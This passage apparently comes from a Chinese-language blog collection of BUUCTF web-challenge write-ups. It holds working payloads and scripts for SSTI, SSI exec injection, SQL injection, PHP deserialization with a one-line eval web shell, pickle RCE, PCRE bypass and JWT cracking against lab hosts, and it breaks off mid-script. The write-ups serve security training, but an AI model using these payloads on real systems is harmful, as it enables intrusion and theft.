        if self.checkSign():
            if "scan" in self.action:
                tmpfile = open("./%s/result.txt" % self.sandbox, 'w')
                resp = scan(self.param)
                if resp == "Connection Timeout":
                    result['data'] = resp
                else:
                    print resp
                    tmpfile.write(resp)
                tmpfile.close()
                result['code'] = 200
            if "read" in self.action:
                f = open("./%s/result.txt" % self.sandbox, 'r')
                result['code'] = 200
                result['data'] = f.read()
            if result['code'] == 500:
                result['data'] = "Action Error"
        else:
            result['code'] = 500
            result['msg'] = "Sign Error"
        return result

    def checkSign(self):
        return getSign(self.action, self.param) == self.sign

@app.route("/geneSign", methods=['GET', 'POST'])
def geneSign():
    param = urllib.unquote(request.args.get("param", ""))
    action = "scan"
    return getSign(action, param)

@app.route('/De1ta', methods=['GET', 'POST'])
def challenge():
    action = urllib.unquote(request.cookies.get("action"))
    param = urllib.unquote(request.args.get("param", ""))
    sign = urllib.unquote(request.cookies.get("sign"))
    ip = request.remote_addr
    if waf(param):
        return "No Hacker!!!!"
    task = Task(action, param, sign, ip)
    return json.dumps(task.Exec())

@app.route('/')
def index():
    return open("code.txt", "r").read()

def scan(param):
    socket.setdefaulttimeout(1)
    try:
        return urllib.urlopen(param).read()[:50]
    except:
        return "Connection Timeout"

def getSign(action, param):
    return hashlib.md5(secert_key + param + action).hexdigest()

def md5(content):
    return hashlib.md5(content).hexdigest()

def waf(param):
    check = param.strip().lower()
    if check.startswith("gopher") or check.startswith("file"):
        return True
    else:
        return False

if __name__ == '__main__':
    app.debug = False
    app.run(host='0.0.0.0', port=80)
```

```
/geneSign?param=flag.txtread
```

```
/De1ta?param=flag.txt
Cookie:action=readscan;sign=819ef9a9800ac15546b246d3e41d2154;
```

## [BJDCTF2020]EasySearch

也是扫不了，buu平台大部分的都会弹429，看一下题目

```
http://6306a09b-f1f5-46ed-a023-63c63bacb767.node5.buuoj.cn:81/index.php.swp
```

```php
<?php
	ob_start();
	function get_hash(){
		$chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789!@#$%^&*()+-';
		$random = $chars[mt_rand(0,73)].$chars[mt_rand(0,73)].$chars[mt_rand(0,73)].$chars[mt_rand(0,73)].$chars[mt_rand(0,73)];//Random 5 times
		$content = uniqid().$random;
		return sha1($content);
	}
    header("Content-Type: text/html;charset=utf-8");
	***
    if(isset($_POST['username']) and $_POST['username'] != '' )
    {
        $admin = '6d0bc1';
        if ( $admin == substr(md5($_POST['password']),0,6)) {
            echo "<script>alert('[+] Welcome to manage system')</script>";
            $file_shtml = "public/".get_hash().".shtml";
            $shtml = fopen($file_shtml, "w") or die("Unable to open file!");
            $text = '
            ***
            ***
            <h1>Hello,'.$_POST['username'].'</h1>
            ***
			***';
            fwrite($shtml,$text);
            fclose($shtml);
            ***
			echo "[!] Header  error ...";
        } else {
            echo "<script>alert('[!] Failed')</script>";

    }else
    {
	***
    }
	***
?>
```

先爆破一下

```python
import hashlib

# 目标值
target = '6d0bc1'

for i in range(10000000):
    password = str(i).zfill(6)
    hash_md5 = hashlib.md5(password.encode()).hexdigest()

    if hash_md5[:6] == target:
        print(f"Found password: {password}")
        break
#Found password: 2020666
```

- 登录成功后，未过滤的`$_POST['username']`直接写入.shtml文件
- 若服务器启用SSI（Server Side Includes），可构造恶意用户名注入SSI指令

  提示：`public/2cdabc9bda70f7f3c537f020be9aa2ef02a4db69.shtml`

```html
<!--#exec cmd="whoami"-->
```

```html
<!--#exec cmd="ls /"-->
```

```html
<!--#exec cmd="cat ../flag_990c66bf85a09c664f0b6741840499b2"-->
```

## [GYCTF2020]FlaskApp

```bash
http://29d03887-2e28-449d-97a5-32e18c964cbe.node5.buuoj.cn/console
```

有弹窗的，应该考察的是python的pin吧

### 0x01

先尝试一下

```
{{1+1}}
e3sxKzF9fQ==
```

```
{{{}.__class__.__mro__[-1].__subclasses__()[102].__init__.__globals__['open']('/etc/passwd').read()}}
e3t7fS5fX2NsYXNzX18uX19tcm9fX1stMV0uX19zdWJjbGFzc2VzX18oKVsxMDJdLl9faW5pdF9fLl9fZ2xvYmFsc19fWydvcGVuJ10oJy9ldGMvcGFzc3dkJykucmVhZCgpfX0NCg==
```

```bash
root:x:0:0:root:/root:/bin/bash daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin bin:x:2:2:bin:/bin:/usr/sbin/nologin sys:x:3:3:sys:/dev:/usr/sbin/nologin sync:x:4:65534:sync:/bin:/bin/sync games:x:5:60:games:/usr/games:/usr/sbin/nologin man:x:6:12:man:/var/cache/man:/usr/sbin/nologin lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin mail:x:8:8:mail:/var/mail:/usr/sbin/nologin news:x:9:9:news:/var/spool/news:/usr/sbin/nologin uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin proxy:x:13:13:proxy:/bin:/usr/sbin/nologin www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin backup:x:34:34:backup:/var/backups:/usr/sbin/nologin list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin _apt:x:100:65534::/nonexistent:/usr/sbin/nologin flaskweb:x:1000:1000::/home/flaskweb:/bin/sh
```

```
username:flaskweb
```

```
路径:/usr/local/lib/python3.7/site-packages/flask/app.py
```

```
{{{}.__class__.__mro__[-1].__subclasses__()[102].__init__.__globals__['open']('/sys/class/net/eth0/address').read()}}
e3t7fS5fX2NsYXNzX18uX19tcm9fX1stMV0uX19zdWJjbGFzc2VzX18oKVsxMDJdLl9faW5pdF9fLl9fZ2xvYmFsc19fWydvcGVuJ10oJy9zeXMvY2xhc3MvbmV0L2V0aDAvYWRkcmVzcycpLnJlYWQoKX19
12:a3:50:49:14:8e
#mac地址
```

```
{{{}.__class__.__mro__[-1].__subclasses__()[102].__init__.__globals__['open']('/proc/self/cgroup').read()}}
e3t7fS5fX2NsYXNzX18uX19tcm9fX1stMV0uX19zdWJjbGFzc2VzX18oKVsxMDJdLl9faW5pdF9fLl9fZ2xvYmFsc19fWydvcGVuJ10oJy9wcm9jL3NlbGYvY2dyb3VwJykucmVhZCgpfX0=
2304f2d299bd73bcfe2a090fa3f07be99553be66d6c89806e71cbaf858fbf7e7
2ba422d5480704d63dbd229aac7073a77b7e06f7c9b017ca337a798ea3146f03
```

```
{{{}.__class__.__mro__[-1].__subclasses__()[102].__init__.__globals__['open']('/etc/machine-id').read()}}
```

```python
import hashlib
from itertools import chain

probably_public_bits = [
    'flaskweb',#服务器运行flask所登录的用户名
    'flask.app',#modname
    'Flask',#getattr(app, "\_\_name__", app.\_\_class__.\_\_name__)
    '/usr/local/lib/python3.7/site-packages/flask/app.py',#flask库下app.py的绝对路径
]

private_bits = [
    '20492635935886',#当前网络的mac地址的十进制数
    '2304f2d299bd73bcfe2a090fa3f07be99553be66d6c89806e71cbaf858fbf7e7'#机器的id
]

h = hashlib.md5()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')
cookie_name = '__wzd' + h.hexdigest()[:20]
num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]
rv =None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num
print(rv)
```

原理都是对的不知道为什么跑不出来

### 0x02

读取app.py

```
{{{}.__class__.__mro__[-1].__subclasses__()[102].__init__.__globals__['open']('app.py').read()}}
e3t7fS5fX2NsYXNzX18uX19tcm9fX1stMV0uX19zdWJjbGFzc2VzX18oKVsxMDJdLl9faW5pdF9fLl9fZ2xvYmFsc19fWydvcGVuJ10oJ2FwcC5weScpLnJlYWQoKX19
```

```python
from flask import Flask, render_template, request, flash, redirect, url_for, abort
from flask_wtf import FlaskForm
from wtforms import StringField, SubmitField
from wtforms.validators import DataRequired
from flask_bootstrap import Bootstrap
import base64
import os

app = Flask(__name__)
app.config['SECRET_KEY'] = os.getenv('SECRET_KEY', 's_e_c_r_e_t_k_e_y')  # 从环境变量中读取 SECRET_KEY
bootstrap = Bootstrap(app)

class NameForm(FlaskForm):
    text = StringField('BASE64加密', validators=[DataRequired()])
    submit = SubmitField('提交')

class NameForm1(FlaskForm):
    text = StringField('BASE64解密', validators=[DataRequired()])
    submit = SubmitField('提交')

def waf(str):
    black_list = [
        "flag", "os", "system", "popen", "import", "eval", "chr", "request",
        "subprocess", "commands", "socket", "hex", "base64", "*", "?"
    ]
    for x in black_list:
        if x in str.lower():
            abort(403)  # Forbidden

@app.route('/hint', methods=['GET'])
def hint():
    txt = "失败乃成功之母！！"
    return render_template("hint.html", txt=txt)

@app.route('/', methods=['POST', 'GET'])
def encode():
    if request.form.get('text'):
        text = request.form.get("text")
        text_encode = base64.b64encode(text.encode()).decode()
        tmp = "结果 : {0}".format(text_encode)
        flash(tmp)
        return redirect(url_for('encode'))
    else:
        form = NameForm()
        return render_template("index.html", form=form, method="加密", img="flask.png")

@app.route('/decode', methods=['POST', 'GET'])
def decode():
    if request.form.get('text'):
        text = request.form.get("text")
        try:
            text_decode = base64.b64decode(text.encode()).decode()
        except Exception as e:
            flash("无效的 base64 字符串")
            return redirect(url_for('decode'))

        if waf(text_decode):
            flash("no no no !!")
            return redirect(url_for('decode'))

        tmp = "结果 : {0}".format(text_decode)
        flash(tmp)
        return redirect(url_for('decode'))
    else:
        form = NameForm1()
        return render_template("index.html", form=form, method="解密", img="flask1.png")

@app.route('/<name>', methods=['GET'])
def not_found(name):
    return render_template("404.html", name=name)

if __name__ == '__main__':
    app.run(host="0.0.0.0", port=5000, debug=True)
```

```python
{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__'].open('txt.galf_eht_si_siht/'[::-1],'r').read() }}{% endif %}{% endfor %}
```

## [WUSTCTF2020]颜值成绩查询

参考2019年的极客大挑战

```python
# -*- coding:utf-8 -*-
# Author: 0raN9e
# Challenge: [WUSTCTF2020]颜值成绩查询
import requests

url = 'http://5cdb17da-f3cb-48d7-9db4-88e23596213f.node5.buuoj.cn:81/?stunum='
flag = ''
for i in range(1, 50):
    head, tail = 32, 127
    while head < tail:
        mid = (head + tail) // 2
        #payload = f"''or(ascii(substr(database(),{i},1))>{mid})"
        # ctf
        #payload = f"''or(ascii(substr((select(group_concat(TABLE_NAME))from(information_schema.tables)where(table_schema=database())),{i},1))>{mid})"
        #payload = f"''or(ascii(substr((select(group_concat(column_NAME))from(information_schema.columns)where(table_name='flag')),{i},1))>{mid})"
        payload = f"''or(ascii(substr((select(group_concat(value))from(flag)),{i},1))>{mid})"
        r = requests.get(url + payload)
        if 'admin' in r.text:
            head = mid + 1
        else:
            tail = mid

        mid = (head + tail) // 2

    flag += chr(mid)
    print(flag)

    if head == 32:
        break
```

## [FBCTF2019]RCEService

buu没给附件，去网上找一个

```php
<?php
putenv('PATH=/home/rceservice/jail');
if (isset($_REQUEST['cmd'])) {
  $json = $_REQUEST['cmd'];

  if (!is_string($json)) {
    echo 'Hacking attempt detected<br/><br/>';
  } elseif (preg_match('/^.*(alias|bg|bind|break|builtin|case|cd|command|compgen|complete|continue|declare|dirs|disown|echo|enable|eval|exec|exit|export|fc|fg|getopts|hash|help|history|if|jobs|kill|let|local|logout|popd|printf|pushd|pwd|read|readonly|return|set|shift|shopt|source|suspend|test|times|trap|type|typeset|ulimit|umask|unalias|unset|until|wait|while|[\x00-\x1FA-Z0-9!#-\/;-@\[-`|~\x7F]+).*$/', $json)) {
    echo 'Hacking attempt detected<br/><br/>';
  } else {
    echo 'Attempting to run command:<br/>';
    $cmd = json_decode($json, true)['cmd'];
    if ($cmd !== NULL) {
      system($cmd);
    } else {
      echo 'Invalid input';
    }
    echo '<br/><br/>';
  }
}
?>
```

```json
{"cmd": "ls"}
```

### 0x01

PCRE绕过

```python
import requests

#payload = '{"cmd":"/usr/bin/find / -name flag", "abc":"' + 'a' * 1000000 + '"}'
payload = '{"cmd":"/bin/cat /home/rceservice/flag", "abc":"' + 'a' * 1000000 + '"}'

res = requests.post("http://ea3b493e-2225-4f14-a9cc-394b71027a36.node5.buuoj.cn:81/",data={"cmd": payload})
print(res.text)
```

### 0x02

正则表达式是 `^...$` 格式 如果没有修饰符m 那么^只会匹配第一行的内容

```bash
?cmd={%0a"cmd":"/bin/cat /home/rceservice/flag"%0a}
```

## [SUCTF 2019]Pythonginx

```python
from flask import Flask, request
from urllib import parse
from urllib.parse import urlsplit, urlunsplit
import urllib.request

app = Flask(__name__)

@app.route('/getUrl', methods=['GET', 'POST'])
def getUrl():
    # 获取请求中的 url 参数
    url = request.args.get("url")

    # 解析 URL 并获取主机名
    host = parse.urlparse(url).hostname

    # 如果主机名是 'suctf.cc'，返回错误信息
    if host == 'suctf.cc':
        return "我扌 your problem? 111"

    # 将 URL 拆分为多个部分
    parts = list(urlsplit(url))
    host = parts[1]

    # 再次检查主机名是否为 'suctf.cc'
    if host == 'suctf.cc':
        return "我扌 your problem? 222 " + host

    # 对主机名进行 IDNA 编码和解码
    newhost = []
    for h in host.split('.'):
        newhost.append(h.encode('idna').decode('utf-8'))

    # 更新 URL 的主机名部分
    parts[1] = '.'.join(newhost)

    # 去掉 URL 中的空格
    finalUrl = urlunsplit(parts).split(' ')[0]

    # 再次解析最终 URL 并获取主机名
    host = parse.urlparse(finalUrl).hostname

    # 如果主机名是 'suctf.cc'，则尝试打开该 URL 并返回内容
    if host == 'suctf.cc':
        return urllib.request.urlopen(finalUrl).read()
    else:
        # 否则返回错误信息
        return "我扌 your problem? 333"

if __name__ == '__main__':
    app.run()
```

感觉是unicode的绕过读取

```
file://suctf.c%E2%84%82/../../../../../../usr/fffffflag
```

buu的环境问题，读不了了

## [0CTF 2016]piapiapia

扫不了，看一下有register.php和config.php,发现有www.zip，源码泄露下载看一下内容

可以看到一堆正则过滤了收集到的信息，最后序列化作为`update_profile`的参数

模拟一下序列化数据

```php
<?php
$profile['phone'] = '139999999999';
$profile['email'] = '[email protected]';
$profile['nickname'] = '1';
$profile['photo'] = 'upload/';
$temp=serialize($profile);
var_dump($temp);
?>
```

filter函数如下，明显本题是字符增多的类型

```php
	public function filter($string) {
		$escape = array('\'', '\\\\');
		$escape = '/' . implode('|', $escape) . '/';
		$string = preg_replace($escape, '_', $string);
		$safe = array('select', 'insert', 'update', 'delete', 'where');
		$safe = '/' . implode('|', $safe) . '/i';
		return preg_replace($safe, 'hacker', $string);
	}
```

简化来看

```php
<?php

$profile['phone'] = $_POST['phone'];
$profile['email'] = $_POST['email'];
$profile['nickname'] = $_POST['nickname'];
$profile['photo'] = 'upload/';

$str1 = filter(serialize($profile));
var_dump($str1);

echo "<br/>";

$str2 = unserialize($str1);
echo "nickname:".$str2['nickname'];
echo "<br/>";
echo "photo:".$str2['photo'];

function filter($string) {
    $escape = array('\'', '\\\\');
    $escape = '/' . implode('|', $escape) . '/';
    $string = preg_replace($escape, '_', $string);

    $safe = array('select', 'insert', 'update', 'delete', 'where');
    $safe = '/' . implode('|', $safe) . '/i';
    return preg_replace($safe, 'hacker', $string);
}
?>
```

按照下列参数进行提交，返回的序列化结果

```
phone=11111111111&[email protected]&nickname=fany
```

```
a:4:{s:5:"phone";s:11:"11111111111";s:5:"email";s:10:"[email protected]";s:8:"nickname";s:4:"fany";s:5:"photo";s:7:"upload/";}
```

```bash
POST /update.php HTTP/1.1
Host: 149207a3-f3e1-49fe-98cf-4e343b874028.node5.buuoj.cn:81
Content-Length: 734
Cache-Control: max-age=0
Origin: http://149207a3-f3e1-49fe-98cf-4e343b874028.node5.buuoj.cn:81
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryjLKoCsSu5GGm2tv3
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36 Edg/133.0.0.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://149207a3-f3e1-49fe-98cf-4e343b874028.node5.buuoj.cn:81/update.php
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Cookie: PHPSESSID=b27b5fbd98b0841002a5f68b763d1853
Connection: close

------WebKitFormBoundaryjLKoCsSu5GGm2tv3
Content-Disposition: form-data; name="phone"

11111111111
------WebKitFormBoundaryjLKoCsSu5GGm2tv3
Content-Disposition: form-data; name="email"

[email protected]
------WebKitFormBoundaryjLKoCsSu5GGm2tv3
Content-Disposition: form-data; name="nickname[]"

wherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewherewhere";}s:5:"photo";s:10:"config.php";}
------WebKitFormBoundaryjLKoCsSu5GGm2tv3
Content-Disposition: form-data; name="photo"; filename="shell1.php"
Content-Type: application/octet-stream

<?php @eval($_POST['cmd']);?>
------WebKitFormBoundaryjLKoCsSu5GGm2tv3--
```

前端base解密

```php
<?php
$config['hostname'] = '127.0.0.1';
$config['username'] = 'root';
$config['password'] = 'qwertyuiop';
$config['database'] = 'challenges';
$flag = 'flag{07b902bf-fbef-4d4e-a503-f64b788fcbaa}';
?>
```

## [Zer0pts2020]Can you guess it?

```
<?php
include 'config.php'; // FLAG is defined in config.php

if (preg_match('/config\.php\/*$/i', $_SERVER['PHP_SELF'])) {
  exit("I don't know what you are thinking, but I won't let you read it :)");
}

if (isset($_GET['source'])) {
  highlight_file(basename($_SERVER['PHP_SELF']));
  exit();
}

$secret = bin2hex(random_bytes(64));
if (isset($_POST['guess'])) {
  $guess = (string) $_POST['guess'];
  if (hash_equals($secret, $guess)) {
    $message = 'Congratulations! The flag is: ' . FLAG;
  } else {
    $message = 'Wrong.';
  }
}
?>
<!doctype html>
<html lang="en">
  <head>
    <meta charset="utf-8">
    <title>Can you guess it?</title>
  </head>
  <body>
    <h1>Can you guess it?</h1>
    <p>If your guess is correct, I'll give you the flag.</p>
    <p><a href="?source">Source</a></p>
    <hr>
<?php if (isset($message)) { ?>
    <p><?= $message ?></p>
<?php } ?>
    <form action="index.php" method="POST">
      <input type="text" name="guess">
      <input type="submit">
    </form>
  </body>
</html>
```

[PHP :: Bug #62119 :: basename broken with non-ASCII-chars](https://bugs.php.net/bug.php?id=62119)

参考文章

找到了`basename()`函数的一个问题，它会去掉文件名开头的非ASCII值：

```
/index.php/config.php/%ff?source
```

这题本质上考察的是一个小trick，下面是障眼法

## [MRCTF2020]套娃

先看源码

```html
<!--
//1st
$query = $_SERVER['QUERY_STRING'];

 if( substr_count($query, '_') !== 0 || substr_count($query, '%5f') != 0 ){
    die('Y0u are So cutE!');
}
 if($_GET['b_u_p_t'] !== '23333' && preg_match('/^23333$/', $_GET['b_u_p_t'])){
    echo "you are going to the next ~";
}
!-->
```

第一层参考

[利用PHP的字符串解析特性Bypass - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/web/213359.html)

```
?b u p t=23333%0a
```

第二层

用控制台跑一下

```
post me Merak
```

随便输入就可以进入

```php
 <?php
error_reporting(0);
include 'takeip.php';
ini_set('open_basedir','.');
include 'flag.php';

if(isset($_POST['Merak'])){
    highlight_file(__FILE__);
    die();
}

function change($v){
    $v = base64_decode($v);
    $re = '';
    for($i=0;$i<strlen($v);$i++){
        $re .= chr ( ord ($v[$i]) + $i*2 );
    }
    return $re;
}
echo 'Local access only!'."<br/>";
$ip = getIp();
if($ip!='127.0.0.1')
echo "Sorry,you don't have permission!  Your ip is :".$ip;
if($ip === '127.0.0.1' && file_get_contents($_GET['2333']) === 'todat is a happy day' ){
echo "Your REQUEST is:".change($_GET['file']);
echo file_get_contents(change($_GET['file'])); }
?>
```

写个反写

```php
<?php
$re='flag.php';
$v='';
for($i=0;$i<strlen($re);$i++){
    $v.=chr(ord($re[$i])-$i*2);
}
$v=base64_encode($v);
var_dump($v);
```

这里代理ip过滤了常见的几个，可以使用`Client-ip`

```bash
/secrettw.php?2333=data:text/plain,todat is a happy day&file=ZmpdYSZmXGI=
```

## [CSCCTF 2019 Qual]FlaskLight

用fenjing梭哈

```bash
cat /flasklight/coomme_geeeett_youur_flek
```

```
{{cycler.next['__g''lobals__'].__builtins__.__import__('os').popen('cat /flasklight/coomme_geeeett_youur_flek').read()}}
```

## [watevrCTF-2019]Cookie Store

看cookie值base64解码

```
{"money": 100, "history": []}
eyJtb25leSI6IDEwMCwgImhpc3RvcnkiOiBbXX0=
```

然后直接购买就行了

## [WUSTCTF2020]CV Maker

```
Warning: mysqli_set_charset() expects exactly 2 parameters, 1 given in /var/www/html/index.php on line 256
```

先注册之后进入网页

之后换头像上传一个图片马带gif89,然后抓包改php就行，然后看网页源码得知具体位置，最后蚁剑连一下得到flag

## [CISCN2019 华北赛区 Day1 Web2]ikun

一个生成的网站，有提示需要买到Lv6，然后就没有然后了

## 分析

下面有很多Lv2-Lv5的，可以尝试写个脚本找到网页

点击图片看名称，`src="/static/img/lv/lv3.png"`写脚本爆一下看看哪页有lv6.png的内容

```python
import requests

url = "http://c66eb3e7-b146-49bb-b9c7-e58d5fef7173.node5.buuoj.cn:81/shop?page="
for i in range(0, 300):
    response = requests.get(url+str(i))
    if "lv6.png" in response.text:
        print(i)
        break
```

可以在181页找到内容，这里先常规注册一个账号，给了10price

![2024-09-04155642](D:/blog/source/images/每日一题/2024-09-04155642.png)

很明显需要尝试改一下内容，购买的时候抓包一下，把discount改的很小就行

![2024-09-04160139](d:/blog/source/images/%E6%AF%8F%E6%97%A5%E4%B8%80%E9%A2%98/2024-09-04160139.png)

然后应该考察的内容是cookie的内容，发现有jwt,用jwt网站看一下内容，修改成admin需要有密钥，用工具可以跑一下

```bash
git clone https://github.com/brendan-rius/c-jwt-cracker.git
```

然后根据github上面的要求docker一下就行了，得到了密钥进行修改，将新的jwt修改发包刷新，看到一个压缩包，解压在Admin.py里发现了pickle的moudle,注意到有pickle的利用，在这边进行突破，最后得到flag

用分析的脚本搜索，进入?page=181,然后点击购买就行抓包，利用jwt修改admin，需要爆破密钥

得到密钥是1Kun，随后修改得到可用的jwt

```bash
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIn0.40on__HQ8B2-wM1ZSwax3ivRK4j54jlaXv-1JjQynjo
```

修改成为admin,看网页的源码得到下载的`www.zip`定位到Admin.py里面的pickle,找到关键代码

尝试写利用脚本，这里需要注意的是用python2的环境，而且os.system并不会成功打通，可以使用commands进行利用

```python
import pickle
import urllib
import commands
class exp(object):
    def __reduce__(self):
        return (commands.getoutput,('ls /',))

orange = exp()

print(urllib.quote(pickle.dumps(orange)))
```

先ls找到了flag.txt，然后cat /flag.txt，就可以得到flag了

## [红明谷CTF 2021]write_shell

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
function check($input){
    if(preg_match("/'| |_|php|;|~|\\^|\\+|eval|{|}/i",$input)){
        // if(preg_match("/'| |_|=|php/",$input)){
        die('hacker!!!');
    }else{
        return $input;
    }
}

function waf($input){
  if(is_array($input)){
      foreach($input as $key=>$output){
          $input[$key] = waf($output);
      }
  }else{
      $input = check($input);
  }
}

$dir = 'sandbox/' . md5($_SERVER['REMOTE_ADDR']) . '/';
if(!file_exists($dir)){
    mkdir($dir);
}
switch($_GET["action"] ?? "") {
    case 'pwd':
        echo $dir;
        break;
    case 'upload':
        $data = $_GET["data"] ?? "";
        waf($data);
        file_put_contents("$dir" . "index.php", $data);
}
?>
```

先输入

```bash
http://c75cb75c-dba5-447f-89ba-1cb4150b1e78.node5.buuoj.cn:81/?action=pwd
```

看一下路径

```
sandbox/fc3f8d0d99ccdde85c8cfc624fe94c32/
```

```bash
http://c75cb75c-dba5-447f-89ba-1cb4150b1e78.node5.buuoj.cn:81/?action=upload&data=<?echo%09`ls%09/`?>
```

```
flllllll1112222222lag
http://c75cb75c-dba5-447f-89ba-1cb4150b1e78.node5.buuoj.cn:81/?action=upload&data=<?echo%09`cat%09/flllllll1112222222lag`?>
```

最后得到flag

## [RCTF2015]EasySQL

先注册

```
admin'#
```

然后再登录

发现没有东西，应该是二次注入，用bp来fuzz一下

```
1	length 	200	false	false	521
3	handler	200	false	false	521
4	like	200	false	false	521
5	select 	200	false	false	521
6	sleep	200	false	false	521
8	delete	200	false	false	521
13	BENCHMARK	200	false	false	521
15	left	200	false	false	521
17	insert	200	false	false	521
20	right	200	false	false	521
25	handler	200	false	false	521
26	-- -	200	false	false	521
36	<>	200	false	false	521
39	<	200	false	false	521
44	AND	200	false	false	521
56	length 	200	false	false	521
61	ascii	200	false	false	521
62	select 	200	false	false	521
64	left	200	false	false	521
65	right	200	false	false	521
74	/**/	200	false	false	521
75	anandd	200	false	false	521
82	LEFT	200	false	false	521
84	sleep	200	false	false	521
85	LIKE	200	false	false	521
95	ORDER	200	false	false	521
96	ORD	200	false	false	521
110	AND	200	false	false	521
114	delete	200	false	false	521
126	DELETE	200	false	false	521
128	floor	200	false	false	521
129	rand()	200	false	false	521
136	ORD	200	false	false	521
139	order 	200	false	false	521
142	ORDER	200	false	false	521
143	OUTFILE	200	false	false	521
156	benchmark	200	false	false	521
159	substring	200	false	false	521
160	ord	200	false	false	521
164	VARCHAR	200	false	false	521
169	`	200	false	false	521
170	  	200	false	false	521
173	%0a	200	false	false	521
175	mid	200	false	false	521
179	RLIKE	200	false	false	521
181	sys schemma	200	false	false	521
185	FLOOR	200	false	false	521
187	INFILE	200	false	false	521
189	%0c	200	false	false	521
191	%0d	200	false	false	521
194	@	200	false	false	521
```

过滤了以上内容

```sql
1'|show(database())#
```

不行

```sql
"||(updatexml(1,concat(0x7e,database(),0x7e),1))#
```

有报错

```sql
"||(updatexml(1,concat(0x7e,database(),0x7e),1))#
XPATH syntax error: '~web_sqli~'
```

```sql
123"||(updatexml(1,concat(0x3a,(select(group_concat(table_name))from(information_schema.tables)where(table_schema=database()))),1))#
XPATH syntax error: ':article,flag,users'
```

```sql
123"||(updatexml(1,concat(0x3a,(select(group_concat(column_name))from(information_schema.columns)where(table_name='flag'))),1))#
XPATH syntax error: ':flag'
```

```sql
123"||(updatexml(1,concat(0x3a,(select(flag)from(flag))),1))#
XPATH syntax error: ':RCTF{Good job! But flag not her'
```

```sql
123"||(updatexml(1,concat(0x3a,(select(group_concat(column_name))from(information_schema.columns)where(table_name='users'))),1))#
XPATH syntax error: ':name,pwd,email,real_flag_1s_here'
```

```sql
123"||(updatexml(1,concat(0x3a,(select(real_flag_1s_here)from(users))),1))#
Subquery returns more than 1 row
```

```sql
123"||(updatexml(1,concat(0x3a,(select(group_concat(real_flag_1s_here))from(users))),1))#
```

```sql
123"||(updatexml(1,concat(0x3a,(select(group_concat(real_flag_1s_here))from(users)where(real_flag_1s_here)regexp('^f'))),1))#
flag{bbcb1bb3-5d0b-4c78-afea-77
```

```sql
123"||(updatexml(1,concat(0x3a,reverse((select(group_concat(real_flag_1s_here))from(users)where(real_flag_1s_here)regexp('^f')))),1))#
}c581b48e4277-aefa-87c4-b0d5-3b
b3-5d0b-4c78-afea-7724e84b185c}
```

```
flag{bbcb1bb3-5d0b-4c78-afea-7724e84b185c}
```

## [GWCTF 2019]枯燥的抽奖

看源码跳转

```
http://bfe12956-b1e7-4181-9ab0-bf5ca313b625.node5.buuoj.cn:81/check.php
```

```php
jnGtxhtnDl

<?php
#这不是抽奖程序的源代码！不许看！
header("Content-Type: text/html;charset=utf-8");
session_start();
if(!isset($_SESSION['seed'])){
$_SESSION['seed']=rand(0,999999999);
}

mt_srand($_SESSION['seed']);
$str_long1 = "abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ";
$str='';
$len1=20;
for ( $i = 0; $i < $len1; $i++ ){
    $str.=substr($str_long1, mt_rand(0, strlen($str_long1) - 1), 1);
}
$str_show = substr($str, 0, 10);
echo "<p id='p1'>".$str_show."</p>";

if(isset($_POST['num'])){
    if($_POST['num']===$str){x
        echo "<p id=flag>抽奖，就是那么枯燥且无味，给你flag{xxxxxxxxx}</p>";
    }
    else{
        echo "<p id=flag>没抽中哦，再试试吧</p>";
    }
}
show_source("check.php");
```

已知开头其实是伪随机吧，尝试爆破seed

```python
import random
import string
import threading

# 已知的前10个字符
known_prefix = "jnGtxhtnDl"

# 字符集
str_long1 = string.ascii_lowercase + string.digits + string.ascii_uppercase

# 定义一个线程函数，用于检查种子范围
def check_seed_range(seed_start, seed_end):
    for seed in range(seed_start, seed_end):
        # 使用当前种子初始化随机数生成器
        random.seed(seed)

        # 生成20个字符
        str_generated = ''.join(random.choice(str_long1) for _ in range(20))

        # 获取前10个字符
        str_show = str_generated[:10]

        # 如果前10个字符匹配，输出结果
        if str_show == known_prefix:
            print(f"找到匹配的种子: {seed}")
            print(f"完整的20字符字符串: {str_generated}")
            return True

        # 每处理1万个种子输出一次进度
        if seed % 10000 == 0:
            print(f"已检查 {seed} 个种子...")

    return False

# 多线程函数，分配任务到不同线程
def find_seed_in_threads(start, end, num_threads):
    # 每个线程负责一个种子范围
    thread_range = (end - start) // num_threads

    threads = []
    for i in range(num_threads):
        seed_start = start + i * thread_range
        seed_end = start + (i + 1) * thread_range if i != num_threads - 1 else end
        thread = threading.Thread(target=check_seed_range, args=(seed_start, seed_end))
